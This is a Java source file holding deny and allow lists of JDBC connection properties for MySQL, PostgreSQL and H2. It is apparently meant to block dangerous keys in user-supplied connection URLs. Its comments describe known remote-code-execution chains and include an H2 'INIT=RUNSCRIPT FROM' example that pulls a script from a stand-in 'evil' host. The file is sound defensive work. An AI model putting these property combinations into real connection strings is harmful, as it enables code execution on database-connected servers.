package com.platform.security.jdbc;

import java.util.Collections;
import java.util.EnumMap;
import java.util.HashSet;
import java.util.Map;
import java.util.Set;

/**
 * Per-driver property rules.
 *
 * DENIED: properties that let a connection URL load classes, execute
 * statements/scripts, deserialize attacker-controlled data, read local
 * files, or weaken authentication. All entries are stored lowercase and
 * compared case-insensitively against raw AND percent-decoded keys, so
 * driver/version differences in case handling or URL decoding cannot be
 * used to slip a dangerous key past the check.
 *
 * ALLOWED (strict mode only): the properties a report-building user
 * legitimately needs — timeouts, character sets, TLS/certificate
 * settings, fetch behavior. Anything not listed is rejected in
 * STRICT_ALLOWLIST mode.
 */
final class PropertyRules {

    private PropertyRules() {
    }

    /* ------------------------------------------------------------------ */
    /* MySQL (Connector/J)                                                 */
    /* ------------------------------------------------------------------ */

    /**
     * Classic fake-server exploitation chain: autoDeserialize=true plus
     * queryInterceptors=...ServerStatusDiffInterceptor makes the driver
     * deserialize a payload returned by the attacker's fake MySQL server.
     * The other entries are class-loading hooks, local-file reads,
     * statement execution at connect time, or auth weakening.
     */
    private static final Set<String> MYSQL_DENIED = setOf(
            "autodeserialize",
            "queryinterceptors",
            "statementinterceptors",
            "exceptioninterceptors",
            "connectionlifecycleinterceptors",
            "detectcustomcollations",
            "allowloadlocalinfile",
            "allowlocalinfile",
            "allowurlinlocalinfile",
            "allowpublickeyretrieval",
            "allowmultiqueries",
            "initstmt",
            "authenticationplugins",
            "socketfactory",
            "logger",
            "profilereventhandler",
            "clientinfoprovider",
            "parseinfocachefactory",
            "propertiestransform"
    );

    private static final Set<String> MYSQL_ALLOWED = setOf(
            // character set / time zone
            "useunicode", "characterencoding", "characterresults",
            "connectioncollation", "servertimezone",
            // timeouts
            "connecttimeout", "sockettimeout", "maxconnects",
            // TLS / certificates
            "usessl", "requiressl", "verifyservercertificate",
            "sslmode", "enabledtlsprotocols",
            "trustcertificatekeystoreurl", "trustcertificatekeystoretype",
            "trustcertificatekeystorepassword",
            "clientcertificatekeystoreurl", "clientcertificatekeystoretype",
            "clientcertificatekeystorepassword",
            // fetch behavior
            "usecursorfetch", "defaultfetchsize", "usestreamingresult",
            "usereadaheadinput",
            // misc benign
            "zerodatetimebehavior", "usedefaultdatetimeparser",
            "tcpnodelay", "tcpkeepalive", "tcpsndbuf", "tcprcvbuf",
            "useinformationschema", "nullcatalogmeanscurrent",
            "readonly", "autocommit"
    );

    /* ------------------------------------------------------------------ */
    /* PostgreSQL (pgjdbc)                                                 */
    /* ------------------------------------------------------------------ */

    /**
     * socketFactory + socketFactoryArg instantiate an arbitrary class
     * with an attacker-controlled constructor argument (the well-known
     * ClassPathXmlApplicationContext / FileSystemXmlApplicationContext
     * RCE). loggerFile/loggerLevel give arbitrary file write. The others
     * are class-loading hooks of the same kind.
     */
    private static final Set<String> PG_DENIED = setOf(
            "socketfactory",
            "socketfactoryarg",
            "sslfactory",
            "sslfactoryarg",
            "loggerfile",
            "loggerlevel",
            "sslpasswordcallback",
            "authenticationpluginclassname",
            "sspiserviceclass"
    );

    private static final Set<String> PG_ALLOWED = setOf(
            // timeouts
            "connecttimeout", "sockettimeout", "logintimeout",
            "cancelsignaltimeout",
            // TLS / certificates
            "ssl", "sslmode", "sslrootcert", "sslcert", "sslkey",
            "sslpassword", "sslhostnameverifier", "sslenable",
            // session / behavior
            "applicationname", "currentschema", "readonly", "stringtype",
            "options", "preparethreshold", "preparedstatementcachequeries",
            "defaultrowfetchsize", "fetchsize", "rewritebatchedinserts",
            "binarytransfer", "tcpkeepalive",
            "receivebuffersize", "sendbuffersize",
            "targetservertype", "loadbalancehosts", "hostrecheckseconds",
            "assumeminserverversion", "logservererrordetail",
            "preferquerymode", "autosave", "cleanupsavepoints",
            "gssencmode", "gsslib"
    );

    /* ------------------------------------------------------------------ */
    /* H2                                                                  */
    /* ------------------------------------------------------------------ */

    /**
     * INIT executes an arbitrary SQL statement every time a connection
     * opens: INIT=RUNSCRIPT FROM 'http://evil/x.sql' or
     * INIT=CREATE ALIAS ... AS '<java code>' gives remote command
     * execution on the platform server. H2 setting names are
     * case-insensitive, so the check must be too.
     */
    private static final Set<String> H2_DENIED = setOf(
            "init"
    );

    private static final Set<String> H2_ALLOWED = setOf(
            "db_close_delay", "db_close_on_exit", "mode", "user",
            "password", "cache_size", "cache_type", "lock_timeout",
            "lock_mode", "ifexists", "mv_store", "compress",
            "auto_reconnect", "auto_server", "access_mode_data",
            "read_only", "ignorecase", "case_insensitive_identifiers",
            "default_table_engine", "cipher", "file_password_hash",
            "trace_level_file", "trace_level_system_out",
            "non_keywords", "default_null_ordering", "time_zone"
    );

    /* ------------------------------------------------------------------ */

    private static final Map<DriverType, Set<String>> DENIED;
    private static final Map<DriverType, Set<String>> ALLOWED;

    static {
        Map<DriverType, Set<String>> denied = new EnumMap<>(DriverType.class);
        denied.put(DriverType.MYSQL, MYSQL_DENIED);
        denied.put(DriverType.POSTGRESQL, PG_DENIED);
        denied.put(DriverType.H2, H2_DENIED);
        DENIED = Collections.unmodifiableMap(denied);

        Map<DriverType, Set<String>> allowed = new EnumMap<>(DriverType.class);
        allowed.put(DriverType.MYSQL, MYSQL_ALLOWED);
        allowed.put(DriverType.POSTGRESQL, PG_ALLOWED);
        allowed.put(DriverType.H2, H2_ALLOWED);
        ALLOWED = Collections.unmodifiableMap(allowed);
    }

    static Set<String> deniedFor(DriverType type) {
        return DENIED.get(type);
    }

    static Set<String> allowedFor(DriverType type) {
        return ALLOWED.get(type);
    }

    private static Set<String> setOf(String... items) {
        Set<String> s = new HashSet<>();
        Collections.addAll(s, items);
        return Collections.unmodifiableSet(s);
    }
}
